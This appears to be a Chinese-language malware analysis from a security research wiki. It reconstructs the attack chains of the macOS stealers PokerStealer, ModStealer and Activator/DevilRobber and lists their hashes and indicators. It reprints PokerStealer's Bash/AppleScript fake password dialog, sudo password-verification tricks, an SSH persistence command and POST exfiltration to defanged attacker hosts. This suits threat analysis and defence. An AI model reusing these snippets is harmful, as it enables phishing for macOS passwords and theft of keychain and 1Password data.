# [事件] ModStealer与PokerStealer与Activator跨形态脚本及盗版激活器窃取macOS口令与1Password钥匙串

* **攻击类型**：macOS 跨形态脚本与盗版破解载体凭据窃密 · 假系统偏好设置报错诱导弹窗（`osascript` + `System Events`）、盗版软件激活向导窃密与 Node.js 全盘敏感配置扫描
* **活跃时间与地区**：早期 Objective-See 归档期（`PokerStealer`、`Activator`、`DevilRobber`）延续至 2025 年曝光的跨平台 Node.js `ModStealer` · 面向全球 macOS 桌面用户及盗版软件下载群体 · 原文未披露具体发案总数与涉案金额统计
* **涉事软件与样本**：
  * **恶意家族与载体形态**：
    * `PokerStealer`：归档包 `PokerStealer (CorPref).zip`（`3,317` 字节），内含 `7,587` 字节明文 Bash 脚本 `Pokerstealer.sh`（同包含 `readme.txt` `245` 字节）
    * `ModStealer`（2025 年）：跨平台 Node.js 脚本形态窃密器
    * `Activator` 与 `DevilRobber`：藏身盗版商业软件激活向导的 macOS 恶意程序
  * **外传与网络探测端点（`Pokerstealer.sh` 实测）**：`hxxp://psidude[.]com/mailer/mail[.]php`（POST 回传主机信息）、`hxxp://ipid[.]shat[.]net/iponly/`（探测受害者公网 IP）
  * **核心窃密与篡改目标**：macOS 登录口令、`sudo` 管理员/root 权限、`/System/Library/LaunchDaemons/ssh[.]plist`（强制开启系统 SSH 持久化）、系统钥匙串（Keychain）、`1Password.agilekeychain` 密码库及全盘 `*password*` / `*secret*` / `*credential*` 配置文件
  * **本地归档样本哈希**：`Pokerstealer.sh` SHA-256 `2cbb404c723382af5075054756456ec1a6792f2c2da425781920b21e8d2afddf`（归档记录 `6947750b3c84a933d88d9ef794494b47a6fd3dfe2c8c9cc0c5e27d10a2d6e400`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：脚本载体与盗版破解激活向导投递

* **行为序列与强迫交互**：
  1. **脚本假系统修复路径（`PokerStealer`）**：以明文 Bash 脚本 `Pokerstealer.sh` 投递或由外层包装脚本拉起，在终端或用户交互上下文中启动伪装的系统修复流程。
  2. **盗版激活向导路径（`Activator` / `DevilRobber`）**：藏身盗版软件破解激活向导中，在用户试图解锁或“激活”盗版软件功能时同步释放窃密载荷。
  3. **跨平台开发脚本路径（`ModStealer`，2025 年）**：利用 Node.js 跨平台脚本运行，借助开发者与生产力环境中的常见工具链悄然执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术。

#### 阶段 2：伪造「偏好设置文件损坏」恐吓弹窗与个性化隐藏口令框

* **行为序列与强迫交互**：
  1. 在 `PokerStealer` 实样中，脚本函数 `request_password()` 调用 `osascript -l AppleScript` 驱动系统内置的 `System Events` 并执行 `activate`，将弹窗强行置于屏幕最前方。
  2. 对话框标题固定为 `"Password"`，图标引用脚本变量 `${the_icon}`；正文首先制造系统故障恐慌——宣称检测到损坏的偏好设置文件且必须修复，随后动态嵌入当前 macOS 登录用户名 `${the_username}`，要求输入该账户密码以继续修复，借此提高欺骗真实度。
  3. 输入框采用 `default answer "" with hidden answer` 对输入内容做密文掩码遮蔽，且按钮数组仅保留单个 `{"OK"}` 按钮（设为 `default button "OK"`），不提供取消按钮以压缩用户退出余地。
* **真实诱骗原话 / 界面文案**：

> **【PokerStealer 假系统偏好设置报错口令弹窗文案（脚本明文直采）】**
> * 弹窗标题：`"Password"`
> * 弹窗正文：`"A corrupt preference file has been detected and must be repaired. Enter the password for the user account ${the_username} to continue:"`（“检测到偏好设置文件已损坏，必须修复。请输入用户账户 ${the_username} 的密码以继续：”）
> * 按钮文案：`"OK"`

#### 阶段 3：本地管理员口令实时核验与错误递归重弹

* **行为序列与强迫交互**：
  1. 当用户在假弹窗中提交密码后，脚本分别通过两种机制实时验证口令真伪：
     * `test_password()` 函数先执行 `sudo -k` 清空本地 sudo 凭据缓存，再经 `osascript -l AppleScript` 执行 `do shell script "id -u" user name "${the_username}" password "${the_password}" with administrator privileges`，检查返回 UID 是否为 `0`（若为 `0` 则将 `root_access` 置为 `"true"`）。
     * `test_sudo()` 函数采用非交互验证技巧——后台执行 `echo "${the_password}" | sudo -S touch .saywhat 2>/dev/null &`，等待 `sleep 2` 后利用 `stat -xt "%H%M" .saywhat | grep Access | cut -d ' ' -f 2` 比对文件访问时间戳，从而在不依赖 TTY 终端交互的情况下确认 `sudo` 口令是否生效。
  2. 一旦输入为空或本地校验未通过，脚本立即弹出提示口令错误的新对话框，并在受害者点击 `"OK"` 后递归回调 `request_password()` 无限重弹输入框，直到获取真实可用的管理员开机口令。
* **真实诱骗原话 / 界面文案**：

> **【PokerStealer 口令校验失败重弹提示文案（脚本明文直采）】**
> * `"Incorrect password. Click Ok to try again."`（“密码不正确。点击‘确定’重试。”）

#### 阶段 4：系统提权、SSH 持久化、钥匙串与 1Password 敏感凭据收割

* **行为序列与强迫交互**：
  1. **`PokerStealer` 提权持久化与外传**：确认权限后，脚本执行 `sudo /bin/launchctl load -w /System/Library/LaunchDaemons/ssh[.]plist` 开启 macOS 远程 SSH 服务以建立持久化控制入口，同时运行 `dscl . -list /Users authentication_authority` 枚举本机用户认证信息，再借 `curl` 请求 `hxxp://ipid[.]shat[.]net/iponly/` 获取本机公网 IP，并将收集的主机信息变量（如 `${the_message}`）通过 HTTP POST 发送至 `hxxp://psidude[.]com/mailer/mail[.]php`。
  2. **`Activator` / `DevilRobber` 钥匙串与密码库窃取**：盗版激活载体在获取系统权限后，直接定位并窃取 macOS 系统钥匙串以及密码管理软件数据库 `1Password.agilekeychain`。
  3. **`ModStealer`（2025）全盘凭据文件扫荡**：依托 Node.js 跨平台脚本能力递归扫描本地文件系统，批量抓取文件名包含 `*password*`、`*secret*`、`*credential*` 字样的敏感配置与凭据文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面文案。

---

### 真实样本静态逆向与代码对抗特征

* **`Pokerstealer.sh`（SHA-256 `2cbb404c723382af5075054756456ec1a6792f2c2da425781920b21e8d2afddf`，7,587 字节）核心明文实现**：
  * **个性化假系统报错口令弹窗（`request_password()`）**：
    ```bash
    local blahblah="A corrupt preference file has been detected and must be repaired."
    osascript -l AppleScript -e "tell application \"System Events\"" -e "activate" \
      -e "display dialog \"${blahblah} Enter the password for the user account ${the_username} to continue:\" with icon ${the_icon} with title \"Password\" default answer \"\" with hidden answer buttons {\"OK\"} default button \"OK\""
    ```
  * **特权口令校验与错误递归重试（`test_password()` & `test_sudo()`）**：
    ```bash
    sudo -k
    osascript -l AppleScript -e "do shell script \"id -u\" user name \"${the_username}\" password \"${the_password}\" with administrator privileges"
    # 校验 [ "${the_uid}" == "0" ] 后置 root_access="true"；失败则弹出：
    # "Incorrect password. Click Ok to try again."

    echo "${the_password}" | sudo -S touch .saywhat 2>/dev/null &
    sleep 2
    stat -xt "%H%M" .saywhat | grep Access | cut -d ' ' -f 2
    ```
  * **SSH 持久化与信息外传锚点**：
    * 系统认证属性枚举：`dscl . -list /Users authentication_authority`
    * 强制开启远程登录守护进程：`sudo /bin/launchctl load -w /System/Library/LaunchDaemons/ssh.plist`
    * 公网 IP 探测与 POST 外传：`hxxp://ipid[.]shat[.]net/iponly/`、`hxxp://psidude[.]com/mailer/mail[.]php`
* **对抗与演化意义**：`PokerStealer` 仅以纯文本 Bash 配合 `System Events` 原生弹窗与用户名动态模板，构建了此后 macOS 家族（`AMOS`、`Poseidon`、`MacSync` 等）假系统密码框的早期完整原型；而 `ModStealer` 转向 Node.js 跨平台脚本扫描全盘 `*password*`/`*secret*`/`*credential*` 配置，则体现了窃密工具在免编译脚本形态下的横向扩展。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无新增外部网页报告（本档案依据既有事件研判归档与 Objective-See 归档实样明文逆向整理）
* **真实下载样本**：
  * **PokerStealer 脚本与归档（Objective-See 样本池）**：SHA-256 `2cbb404c723382af5075054756456ec1a6792f2c2da425781920b21e8d2afddf`（`Pokerstealer.sh`，`7,587` 字节；原始压缩归档 `PokerStealer (CorPref).zip`，`3,317` 字节）｜样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/PokerStealer_2cbb404c7233_PokerStealer (CorPref).zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/PokerStealer_2cbb404c723382af.sh` ｜解包明文：`corpus/samples/unpacked/2cbb404c723382af/inner_extracted/2cbb404c_Pokerstealer.sh`（[本地实样报告](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/wiki/%5B%E5%AF%86%E7%A0%81%E6%A1%86%E8%AF%B1%E5%AF%BC%5D%20Credential%20Phishing/samples/%5Bsample%5D%20PokerStealer_CorruptPrefDialog_2cbb404c.md)）
